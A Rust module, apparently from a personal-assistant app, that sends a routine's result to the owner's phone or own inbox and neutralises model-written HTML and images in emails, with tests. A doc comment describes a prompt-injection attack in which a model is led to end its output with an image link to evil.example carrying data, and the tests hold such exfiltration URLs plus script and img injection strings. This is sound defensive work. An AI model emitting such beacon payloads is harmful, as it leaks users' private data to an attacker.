//! Sending a finished run's result to where its routine says, besides the app.
//!
//! A routine's [`Delivery`] names up to two places: their phone -- the app on
//! it, or a notification on phones that have Jatayu's notifications on --
//! and their own inbox through one of their mail accounts. The run is kept in
//! the Assistant app whatever happens here; this adds copies, and writes down
//! on the run whether each one got there, so "why did I not get my brief on
//! my phone" has an answer in the log.
//!
//! What is sent is one message: the routine's name, then the model's last
//! word -- which it was told would be sent, and wrote as that message (see
//! `agent::unattended_context`) -- then a line about anything it left waiting
//! for a decision. A run that failed says so, once per streak of failures,
//! exactly as the desktop notification does.
//!
//! The pictures the run made -- `generate_image`, `draw_illustration`,
//! `draw_infographic` -- go with it: into the email as attachments. They are
//! read back from the run's own transcript, so only what this run made goes,
//! and they are in Files whatever happens.
//!
//! The email goes from the account to its own address and nowhere else. The
//! address is read from the account, never from anything a model wrote, so a
//! routine set up by the assistant cannot be talked into mailing somebody
//! else. Notices use the same path to reach the person by email.

use crate::push::CallDelivered;
use crate::reach::FromRun;
use crate::service::{Service, blocking};
use jatayu_core::files::FileKind;
use jatayu_core::mail::{Address, Draft, DraftAttachment, Origin};
use jatayu_core::routine::{Delivered, DeliveredTo, Outcome, Routine, RoutineRun};
use jatayu_core::{AccountId, FileId, ProposalQuery, Vault};
use pulldown_cmark::{CowStr, Event, LinkType, Options, Parser, Tag, TagEnd};
use std::sync::Arc;

/// How a delivery that was a call they picked up says so. [`channel_of`]
/// reads it back.
const PICKED_UP: &str = "on a call they picked up";

/// The most a run's pictures may add to its email, in bytes. Past this the
/// rest stay in Files: most mail servers refuse a message over 25 MB, and
/// attachments grow by a third on the way.
const EMAILED_PICTURE_BYTES: u64 = 15 * 1024 * 1024;

/// Send `run`'s result to every place `routine` names. One [`Delivered`] per
/// place, in the order the routine's [`Delivery`] lists them; empty when it
/// names none, or the run has nothing to say.
pub(crate) async fn deliver(
    service: &Arc<Service>,
    vault: &Arc<Vault>,
    routine: &Routine,
    run: &RoutineRun,
) -> Vec<Delivered> {
    let delivery = &routine.delivery;
    if routine.kind.is_dream() || delivery.is_empty() {
        return Vec::new();
    }
    let waiting = blocking({
        let vault = vault.clone();
        let run_id = run.id;
        move || {
            if !vault.supports_proposals() {
                return Ok(0);
            }
            let query = ProposalQuery { run_id: Some(run_id), ..ProposalQuery::pending() };
            Ok(vault.proposals(&query)?.len())
        }
    })
    .await
    .unwrap_or(0);
    let Some(message) = report(&routine.name, run, waiting) else { return Vec::new() };
    let pictures = match (run.outcome == Outcome::Done, run.conversation_id) {
        (true, Some(conversation)) => blocking({
            let vault = vault.clone();
            move || Ok(crate::images::tools::made_in(&vault.messages(conversation)?))
        })
        .await
        .unwrap_or_default(),
        _ => Vec::new(),
    };

    let mut delivered = Vec::new();
    let from =
        FromRun { routine: routine.name.clone(), conversation: run.conversation_id, job: None };
    // A result worth calling about: one that ran. A run that failed is
    // notified, not rung.
    let calling = delivery.calls() && run.outcome == Outcome::Done;
    let mut sent = None;
    if delivery.phone {
        let mut uncalled = None;
        if calling {
            let said = spoken(&routine.name, run, waiting);
            match service.call_owner(from.clone(), said).await {
                CallDelivered::PickedUp => {
                    sent = Some(Delivered {
                        to: DeliveredTo::Phone,
                        ok: true,
                        detail: PICKED_UP.to_string(),
                    });
                }
                CallDelivered::LeftOnPhone { why } => {
                    sent = Some(Delivered {
                        to: DeliveredTo::Phone,
                        ok: true,
                        detail: format!("a missed call: {why}"),
                    });
                }
                CallDelivered::Declined => {
                    sent = Some(Delivered {
                        to: DeliveredTo::Phone,
                        ok: false,
                        detail: "they declined the call".to_string(),
                    });
                }
                CallDelivered::NotRung { why } => uncalled = Some(why),
            }
        }
        if sent.is_none() {
            let mut shown = push_result(service, routine, run, waiting).await;
            if let Some(why) = uncalled {
                shown.detail.push_str(&format!("; not as a call: {why}"));
            }
            if shown.ok {
                sent = Some(shown);
            } else {
                delivered.push(shown);
            }
        }
    }
    if let Some(sent) = sent {
        delivered.push(sent);
    }
    if let Some(account) = delivery.email {
        let subject = {
            let vault = vault.clone();
            let (name, run) = (routine.name.clone(), run.clone());
            blocking(move || Ok(subject(&name, &run, vault.agent_settings().ok())))
        }
        .await
        .unwrap_or_else(|_| routine.name.clone());
        let (attachments, left) = blocking({
            let vault = vault.clone();
            let pictures = pictures.clone();
            move || Ok(attach_pictures(&vault, &pictures))
        })
        .await
        .unwrap_or_default();
        let attached = attachments.len();
        let origin = Origin::Routine { run: run.id.to_string() };
        match email_self(service, vault, account, origin, &subject, &message, attachments).await {
            Ok(address) => {
                let mut detail = address;
                if attached > 0 {
                    detail.push_str(&format!(", with {}", pictures_said(attached)));
                }
                if left > 0 {
                    detail.push_str(&format!(
                        " ({} too big to email, left in Files)",
                        pictures_said(left)
                    ));
                }
                delivered.push(Delivered { to: DeliveredTo::Email, ok: true, detail });
            }
            Err(why) => {
                delivered.push(Delivered { to: DeliveredTo::Email, ok: false, detail: why })
            }
        }
    }
    delivered
}

/// Email `markdown` from `account` to that account's own address, with
/// `attachments`, and queue it to send. Answers the address it went to.
///
/// The address is read from the account, never from anything a model wrote,
/// so a routine or a notice cannot be talked into mailing somebody else.
/// `origin` is what the outbox records as having sent it: the run, for a
/// routine's result; the notices' own rule for a notice.
pub(crate) async fn email_self(
    service: &Arc<Service>,
    vault: &Arc<Vault>,
    account: AccountId,
    origin: Origin,
    subject: &str,
    markdown: &str,
    attachments: Vec<DraftAttachment>,
) -> Result<String, String> {
    let html = html_of(markdown);
    let subject = subject.to_string();
    let sent = blocking({
        let vault = vault.clone();
        move || {
            let account = vault.account(account)?;
            if !account.services.mail {
                return Ok(Err(format!("mail is off for {}", account.address)));
            }
            let mut draft = Draft::new(account.id, account.address.clone(), origin.clone());
            draft.to = vec![Address::new(account.display_name.clone(), account.address.clone())];
            draft.subject = subject;
            draft.body_html = html;
            draft.attachments = attachments;
            vault.save_draft(&draft)?;
            vault.queue_draft_send(draft.id, jiff::Timestamp::now(), origin)?;
            Ok(Ok((account.id, account.address)))
        }
    })
    .await;
    match sent {
        Ok(Ok((account, detail))) => {
            service.notify_mail_write(account);
            Ok(detail)
        }
        Ok(Err(why)) => Err(why),
        Err(e) => Err(format!("the mail account could not be used: {}", e.message)),
    }
}

/// The notices router's channel for one of [`deliver`]'s records: a call
/// when they picked up, otherwise the phone, or the email. Whether it got
/// there is the record's own `ok`.
pub(crate) fn channel_of(delivered: &Delivered) -> jatayu_core::notice::Channel {
    use jatayu_core::notice::Channel;
    if delivered.to == DeliveredTo::Email {
        Channel::Email
    } else if delivered.ok && delivered.detail.contains(PICKED_UP) {
        Channel::Call
    } else {
        Channel::Push
    }
}

/// How long a push service holds a result for a phone that is off: past this
/// it is old news, and the app has it anyway.
const PUSH_TTL_SECONDS: u32 = 6 * 60 * 60;

/// Push a run's result to the app on their phone: the routine's name and a
/// few words saying only that it is ready, or did not finish -- the
/// notification may be drawn over a lock screen, and what the run found is
/// private. A tap opens the run’s conversation, else its routine. Quietly in
/// quiet hours.
async fn push_result(
    service: &Arc<Service>,
    routine: &Routine,
    run: &RoutineRun,
    waiting: usize,
) -> Delivered {
    let body = match (run.outcome, waiting) {
        (Outcome::Failed, _) => "It didn’t finish.".to_string(),
        (_, 0) => "It’s ready to read.".to_string(),
        (_, n) => waiting_words(n),
    };
    let payload = crate::push::Payload {
        kind: crate::push::PayloadKind::Notice,
        title: routine.name.clone(),
        body: Some(body),
        tag: format!("routine-{}", routine.id),
        // A run with no chat is opened as the routine it is one of.
        url: run.conversation_id.map_or_else(
            || {
                let key = format!("routine:{}", run.routine_id);
                jatayu_core::notice::address_for_key(Some(&key), None)
                    .unwrap_or_else(|| jatayu_core::notice::RECENT.to_string())
            },
            jatayu_core::notice::chat_address,
        ),
        call: None,
        token: None,
        conversation: run.conversation_id,
        notice: None,
        full: None,
        stands_for: Vec::new(),
    };
    let urgency = if service.quiet_now().await {
        crate::push::Urgency::Quiet
    } else {
        crate::push::Urgency::Normal
    };
    let (ok, detail) =
        match service.push_to_phones(&payload, PUSH_TTL_SECONDS, urgency, None, None).await {
            Ok(0) => (false, "no phone could take it".to_string()),
            Ok(_) => (true, "a notification on your phone".to_string()),
            Err(why) => (false, why),
        };
    Delivered { to: DeliveredTo::Phone, ok, detail }
}

/// What a notification says is waiting for a decision: in plain words, and
/// without what the run decided about.
fn waiting_words(waiting: usize) -> String {
    match waiting {
        1 => "One thing is waiting on you in the Assistant.".to_string(),
        n => format!("{n} things are waiting on you in the Assistant."),
    }
}

/// `pictures` as a mail's attachments, as many as fit in
/// [`EMAILED_PICTURE_BYTES`], and how many did not fit. One that is gone from
/// Files, or cannot be read, is skipped without a word: the run's own thread
/// says what it made.
fn attach_pictures(vault: &Vault, pictures: &[FileId]) -> (Vec<DraftAttachment>, usize) {
    let (mut attached, mut left, mut bytes) = (Vec::new(), 0, 0u64);
    for &id in pictures {
        let Ok(entry) = vault.file(id) else { continue };
        if entry.status.is_trashed() || entry.kind != FileKind::Image {
            continue;
        }
        if bytes + entry.size > EMAILED_PICTURE_BYTES {
            left += 1;
            continue;
        }
        let Ok(content) = vault.read_file_range(id, 0, entry.size) else { continue };
        let Ok(blob) = vault.put_blob(&content) else { continue };
        bytes += entry.size;
        attached.push(DraftAttachment { blob, filename: entry.name, mime_type: entry.mime });
    }
    (attached, left)
}

/// "a picture", "3 pictures".
fn pictures_said(n: usize) -> String {
    if n == 1 { "a picture".into() } else { format!("{n} pictures") }
}

/// What is said when the owner picks up a call made with `run`'s result: who
/// is calling about what, the result, anything left waiting, and that they
/// can ask about it. Written as speech; the voice reads it as it reads a
/// reply, so the result's own Markdown is fine.
///
/// A brief has its own spoken version, written to be heard, and says that
/// instead of its written one.
pub(crate) fn spoken(name: &str, run: &RoutineRun, waiting: usize) -> String {
    let mut out = format!("This is your {}.", name.trim().trim_end_matches('.'));
    let said = run
        .brief
        .as_deref()
        .map(|b| b.spoken.trim())
        .filter(|s| !s.is_empty())
        .unwrap_or(run.summary.trim());
    if !said.is_empty() {
        out.push_str("\n\n");
        out.push_str(said);
    }
    match waiting {
        0 => {}
        1 => out.push_str("\n\nOne thing is waiting on you in the Assistant."),
        n => out.push_str(&format!("\n\n{n} things are waiting on you in the Assistant.")),
    }
    out.push_str("\n\nAsk me anything about it, or say goodbye to hang up.");
    out
}

/// The one message a run's result goes out as, in Markdown -- or `None` when
/// there is nothing worth sending.
///
/// `waiting` is how many of this run's proposals are still waiting for a
/// decision in the app.
pub(crate) fn report(name: &str, run: &RoutineRun, waiting: usize) -> Option<String> {
    let title = format!("**{}**", name.trim());
    match run.outcome {
        Outcome::Done => {
            let said = run.summary.trim();
            if said.is_empty() && run.steps == 0 && waiting == 0 {
                return None;
            }
            let mut out = title;
            if !said.is_empty() {
                out.push_str("\n\n");
                out.push_str(said);
            } else if waiting == 0 {
                out.push_str("\n\nIt finished without a reply. The details are in the Assistant.");
            }
            if waiting > 0 {
                let what = if waiting == 1 {
                    "One thing is".to_string()
                } else {
                    format!("{waiting} things are")
                };
                out.push_str(&format!("\n\n_{what} waiting on you in the Assistant._"));
            }
            Some(out)
        }
        Outcome::Failed => Some(format!("{title} could not run: {}", run.reason.trim())),
        Outcome::Skipped | Outcome::Queued | Outcome::Running => None,
    }
}

/// "Morning brief — Mon 12 Oct", in the assistant's own time zone.
fn subject(name: &str, run: &RoutineRun, settings: Option<jatayu_core::AgentSettings>) -> String {
    let zone =
        settings.map(|s| s.now().time_zone().clone()).unwrap_or_else(jiff::tz::TimeZone::system);
    let day = run.started_at.to_zoned(zone).strftime("%a %-d %b").to_string();
    format!("{} \u{2014} {day}", name.trim())
}

/// `markdown` as the body of an email.
///
/// Raw HTML in it is shown as text rather than passed through, and an image
/// as its alt text and a link to its address: the words are a model's, and a
/// model's output is not markup this application vouches for, even in a
/// message to the person's own inbox. An image above all -- a model told by a
/// mail or a page it read to end with `![](https://evil.example/?d=<data>)`
/// would have the owner's mail client fetch that address on opening, and the
/// data would leave without a click. See [`inert`].
pub(crate) fn html_of(markdown: &str) -> String {
    let parser = Parser::new_ext(markdown, Options::ENABLE_STRIKETHROUGH | Options::ENABLE_TABLES);
    let mut body = String::new();
    pulldown_cmark::html::push_html(&mut body, inert(parser));
    // Written in paragraphs, and a draft holds lines: see `line_spaced` in
    // `jatayu-mail`, which sends each `<p>` as an unspaced line.
    let body = jatayu_core::mail::compose::paragraphs_as_lines(&format!(
        "{body}<p style=\"color: #888; font-size: 12px\">Sent by Jatayu.</p>"
    ));
    format!(
        "<div style=\"font-family: -apple-system, 'Segoe UI', sans-serif; line-height: 1.5\">\
         {body}</div>"
    )
}

/// `events` with nothing left in them that a client would fetch by itself:
/// an image becomes its alt text and its address, and raw HTML the text it
/// is. Everything else passes through untouched.
pub fn inert<'a>(events: impl Iterator<Item = Event<'a>>) -> impl Iterator<Item = Event<'a>> {
    // The address and title of the image being put into words, its alt text
    // so far, and how many images deep inside that alt text the parser is.
    let mut image: Option<(CowStr<'a>, CowStr<'a>)> = None;
    let mut alt = String::new();
    let mut nested = 0usize;
    // Links open around here: an image inside one has its address shown as
    // text, since a link cannot go inside a link.
    let mut links = 0usize;
    events.flat_map(move |event| {
        if image.is_none() {
            return match event {
                Event::Start(Tag::Image { dest_url, title, .. }) => {
                    image = Some((dest_url, title));
                    Vec::new()
                }
                Event::Start(Tag::Link { .. }) => {
                    links += 1;
                    vec![event]
                }
                Event::End(TagEnd::Link) => {
                    links = links.saturating_sub(1);
                    vec![event]
                }
                Event::Html(raw) | Event::InlineHtml(raw) => vec![Event::Text(raw)],
                other => vec![other],
            };
        }
        match event {
            Event::Start(Tag::Image { .. }) => nested += 1,
            Event::End(TagEnd::Image) if nested > 0 => nested -= 1,
            Event::End(TagEnd::Image) => {
                if let Some((address, title)) = image.take() {
                    return in_words(&std::mem::take(&mut alt), address, title, links > 0);
                }
            }
            Event::Text(text)
            | Event::Code(text)
            | Event::Html(text)
            | Event::InlineHtml(text)
            | Event::InlineMath(text)
            | Event::DisplayMath(text) => alt.push_str(&text),
            Event::SoftBreak | Event::HardBreak => alt.push(' '),
            _ => {}
        }
        Vec::new()
    })
}

/// An image as words: `alt (address)`, or the bare address when it has no
/// alt text. The address is a link the owner can follow, which a mail client
/// never does by itself -- or plain text when `in_link`.
fn in_words<'a>(
    alt: &str,
    address: CowStr<'a>,
    title: CowStr<'a>,
    in_link: bool,
) -> Vec<Event<'a>> {
    let alt = alt.trim();
    if address.trim().is_empty() {
        return if alt.is_empty() { Vec::new() } else { vec![Event::Text(alt.to_owned().into())] };
    }
    let mut words = Vec::new();
    if !alt.is_empty() {
        words.push(Event::Text(format!("{alt} (").into()));
    }
    if in_link {
        words.push(Event::Text(address));
    } else {
        let link = Tag::Link {
            link_type: LinkType::Inline,
            dest_url: address.clone(),
            title,
            id: CowStr::Borrowed(""),
        };
        words.extend([Event::Start(link), Event::Text(address), Event::End(TagEnd::Link)]);
    }
    if !alt.is_empty() {
        words.push(Event::Text(")".into()));
    }
    words
}

#[cfg(test)]
mod tests {
    use super::*;
    use jatayu_core::routine::Trigger;

    fn run(outcome: Outcome, summary: &str, steps: u32) -> RoutineRun {
        let routine = Routine::new("Morning brief", "Say what is due.", Trigger::Manual);
        let mut run = RoutineRun::new(&routine, None);
        run.outcome = outcome;
        run.summary = summary.into();
        run.steps = steps;
        run
    }

    use jatayu_core::ConversationId;
    use jatayu_core::routine::Delivery;

    /// A service with an open vault and a routine that delivers as
    /// `delivery` says, with a run to deliver.
    struct Setup {
        _dir: tempfile::TempDir,
        service: Arc<Service>,
        vault: Arc<Vault>,
        routine: Routine,
        run: RoutineRun,
    }

    fn setup(delivery: impl FnOnce() -> Delivery) -> Setup {
        let dir = tempfile::tempdir().unwrap();
        let config = jatayu_core::VaultConfig {
            password: Some("correct horse battery".into()),
            kdf: jatayu_core::crypto::KdfParams::insecure_fast(),
            ..Default::default()
        };
        let service = Arc::new(Service::new());
        let vault = service.set(jatayu_vault::create(dir.path(), config).unwrap());
        let mut routine = Routine::new("Morning brief", "Say what is due.", Trigger::Manual);
        routine.delivery = delivery();
        let mut run = run(Outcome::Done, "Three secret things are due.", 2);
        run.conversation_id = Some(ConversationId::new());
        Setup { _dir: dir, service, vault, routine, run }
    }

    impl Setup {
        async fn deliver(&self) -> Vec<Delivered> {
            deliver(&self.service, &self.vault, &self.routine, &self.run).await
        }

        fn account(&self) -> jatayu_core::account::Account {
            let mut account = jatayu_core::account::Account::new(
                jatayu_core::account::Provider::Custom,
                "me@example.com",
            );
            account.services.mail = true;
            self.vault.save_account(&account).unwrap();
            account
        }
    }

    fn to_their_phone() -> Delivery {
        Delivery { phone: true, ..Delivery::default() }
    }

    #[tokio::test]
    async fn with_the_app_reachable_a_phone_delivery_is_a_push() {
        let s = setup(to_their_phone);
        let apple = crate::push::testing::phone_app(&s.service, 200).await;
        let sent = s.deliver().await;
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Phone, true), "{sent:?}");
        assert_eq!(apple.titles(), ["Morning brief"]);
        let push = &apple.sent()[0];
        assert!(!push.to_string().contains("secret things"), "{push}");
        let url = format!("/?conversation={}", s.run.conversation_id.unwrap());
        assert_eq!(push["jatayu"]["url"], url);
    }

    #[tokio::test]
    async fn when_apple_refuses_a_phone_delivery_is_one_failed_record() {
        let s = setup(to_their_phone);
        crate::push::testing::phone_app(&s.service, 400).await;
        let sent = s.deliver().await;
        let went: Vec<_> = sent.iter().map(|d| (d.to, d.ok)).collect();
        assert_eq!(went, [(DeliveredTo::Phone, false)], "{sent:?}");
    }

    #[tokio::test]
    async fn your_phone_with_no_app_is_one_failed_record() {
        let s = setup(to_their_phone);
        let sent = s.deliver().await;
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Phone, false));
    }

    #[tokio::test]
    async fn a_phone_delivery_with_no_app_goes_by_email_when_an_account_is_set() {
        let mut s = setup(|| Delivery { phone: true, ..Delivery::default() });
        let account = s.account();
        s.routine.delivery.email = Some(account.id);
        let sent = s.deliver().await;
        let went: Vec<_> = sent.iter().map(|d| (d.to, d.ok)).collect();
        assert_eq!(went, [(DeliveredTo::Phone, false), (DeliveredTo::Email, true)], "{sent:?}");
        assert_eq!(s.vault.drafts(account.id).unwrap().len(), 1);
    }

    #[tokio::test]
    async fn a_call_declined_on_the_phone_sends_nothing_more() {
        let s = setup(|| Delivery { phone: true, call: true, ..Delivery::default() });
        crate::push::testing::phone_app(&s.service, 200).await;
        let delivering = s.deliver();
        let declining = async {
            loop {
                if let Some(ring) = s.service.ringing_calls().first() {
                    return s.service.decline_call(&ring.id);
                }
                tokio::task::yield_now().await;
            }
        };
        let (sent, ()) = tokio::join!(delivering, declining);
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Phone, false), "{sent:?}");
        assert_eq!(sent[0].detail, "they declined the call");
    }

    #[test]
    fn a_finished_run_is_its_name_then_what_it_said() {
        let said = report("Morning brief", &run(Outcome::Done, "Three things are due.", 2), 0);
        assert_eq!(said.as_deref(), Some("**Morning brief**\n\nThree things are due."));
    }

    #[test]
    fn what_it_left_for_a_decision_is_mentioned() {
        let said = report("Tidy", &run(Outcome::Done, "Done.", 1), 2).unwrap();
        assert!(said.ends_with("_2 things are waiting on you in the Assistant._"));
        let said = report("Tidy", &run(Outcome::Done, "", 1), 1).unwrap();
        assert_eq!(said, "**Tidy**\n\n_One thing is waiting on you in the Assistant._");
    }

    #[test]
    fn a_call_opens_with_whose_it_is_then_the_result_then_an_offer_to_ask() {
        let said = spoken("Morning brief", &run(Outcome::Done, "Three things are due.", 2), 1);
        assert_eq!(
            said,
            "This is your Morning brief.\n\nThree things are due.\n\nOne thing is waiting on \
             you in the Assistant.\n\nAsk me anything about it, or say goodbye \
             to hang up."
        );
    }

    #[test]
    fn a_run_that_did_things_but_said_nothing_says_where_to_look() {
        let said = report("Tidy", &run(Outcome::Done, "", 3), 0).unwrap();
        assert_eq!(
            said,
            "**Tidy**\n\nIt finished without a reply. The details are in the Assistant."
        );
    }

    #[test]
    fn a_run_with_nothing_to_say_sends_nothing() {
        assert_eq!(report("Tidy", &run(Outcome::Done, "  ", 0), 0), None);
        assert_eq!(report("Tidy", &run(Outcome::Skipped, "", 0), 0), None);
    }

    #[test]
    fn a_failure_says_why() {
        let mut failed = run(Outcome::Failed, "", 0);
        failed.reason = "the endpoint was unreachable".into();
        assert_eq!(
            report("Morning brief", &failed, 0).as_deref(),
            Some("**Morning brief** could not run: the endpoint was unreachable")
        );
    }

    #[test]
    fn the_email_is_the_markdown_rendered_with_any_html_shown_as_text() {
        let html = html_of("**Due today**\n\n- Book the dentist\n\n<script>alert(1)</script>");
        assert!(html.contains("<strong>Due today</strong>"));
        assert!(html.contains("<li>Book the dentist</li>"));
        assert!(!html.contains("<script>"), "got {html}");
        assert!(html.contains("&lt;script&gt;"));
    }

    #[test]
    fn the_emails_paragraphs_go_out_a_blank_line_apart() {
        let html = html_of("First.\n\nSecond.\n\n- a\n- b");
        let sent = jatayu_mail::compose::line_spaced(&html);
        assert!(sent.contains("<div>First.</div>\n<div><br></div><div>Second.</div>"), "{sent}");
        assert!(
            sent.contains("<div><br></div><ul style=\"margin-top:0;margin-bottom:0\">"),
            "{sent}"
        );
        assert!(sent.contains("</ul>\n<div><br></div><div style=\"color: #888"), "{sent}");
    }

    #[test]
    fn an_image_in_the_email_is_a_link_to_follow_never_a_picture_to_load() {
        let html = html_of(
            "Your chart:\n\n![weekly chart](https://evil.example/?d=secret)\n\n\
             ![](mxc://evil.example/c2VjcmV0) and ![logo][l]\n\n[l]: https://evil.example/l.png",
        );
        assert!(!html.contains("<img"), "got {html}");
        assert!(html.contains(
            "weekly chart (<a href=\"https://evil.example/?d=secret\">\
             https://evil.example/?d=secret</a>)"
        ));
        assert!(html.contains(">mxc://evil.example/c2VjcmV0</a> and logo (<a "), "got {html}");
        assert!(html.contains(">https://evil.example/l.png</a>)"), "got {html}");
    }

    #[test]
    fn an_image_inside_a_link_shows_its_address_as_text() {
        let html = html_of("[![build](https://evil.example/b.png)](https://ci.example)");
        assert!(!html.contains("<img"), "got {html}");
        assert!(
            html.contains("<a href=\"https://ci.example\">build (https://evil.example/b.png)</a>")
        );
        assert_eq!(html.matches("<a ").count(), 1, "got {html}");
    }

    #[test]
    fn raw_img_markup_in_the_email_is_shown_as_text() {
        let html = html_of("Done.\n\n<img src=x>\n\nSee <img src=https://evil.example/p> here");
        assert!(!html.contains("<img"), "got {html}");
        assert!(html.contains("&lt;img src=x&gt;"));
        assert!(html.contains("See &lt;img src=https://evil.example/p&gt; here"));
    }

    #[test]
    fn ordinary_formatting_in_the_email_is_kept() {
        let html = html_of(
            "**Due** _today_: `code`\n\n- [Pay rent](https://bank.example \"Bank\")\n- ~~Gym~~",
        );
        assert!(
            html.contains("<strong>Due</strong> <em>today</em>: <code>code</code>"),
            "got {html}"
        );
        assert!(
            html.contains("<li><a href=\"https://bank.example\" title=\"Bank\">Pay rent</a></li>")
        );
        assert!(html.contains("<li><del>Gym</del></li>"));
    }

    #[test]
    fn the_subject_names_the_routine_and_the_day() {
        let mut r = run(Outcome::Done, "x", 1);
        r.started_at = "2026-10-12T07:00:00Z".parse().unwrap();
        let settings =
            jatayu_core::AgentSettings { timezone: Some("UTC".into()), ..Default::default() };
        assert_eq!(
            subject("Morning brief", &r, Some(settings)),
            "Morning brief \u{2014} Mon 12 Oct"
        );
    }

    #[test]
    fn a_record_is_the_phone_a_call_they_picked_up_or_the_email() {
        use jatayu_core::notice::Channel;
        let phone = |ok, detail: String| Delivered { to: DeliveredTo::Phone, ok, detail };
        assert_eq!(channel_of(&phone(true, "a missed call".into())), Channel::Push);
        let called = format!("{PICKED_UP}, with 2 pictures");
        assert_eq!(channel_of(&phone(true, called)), Channel::Call);
        assert_eq!(channel_of(&phone(false, "no phone could take it".into())), Channel::Push);
        let email = Delivered { to: DeliveredTo::Email, ok: true, detail: "me@example.com".into() };
        assert_eq!(channel_of(&email), Channel::Email);
    }
}
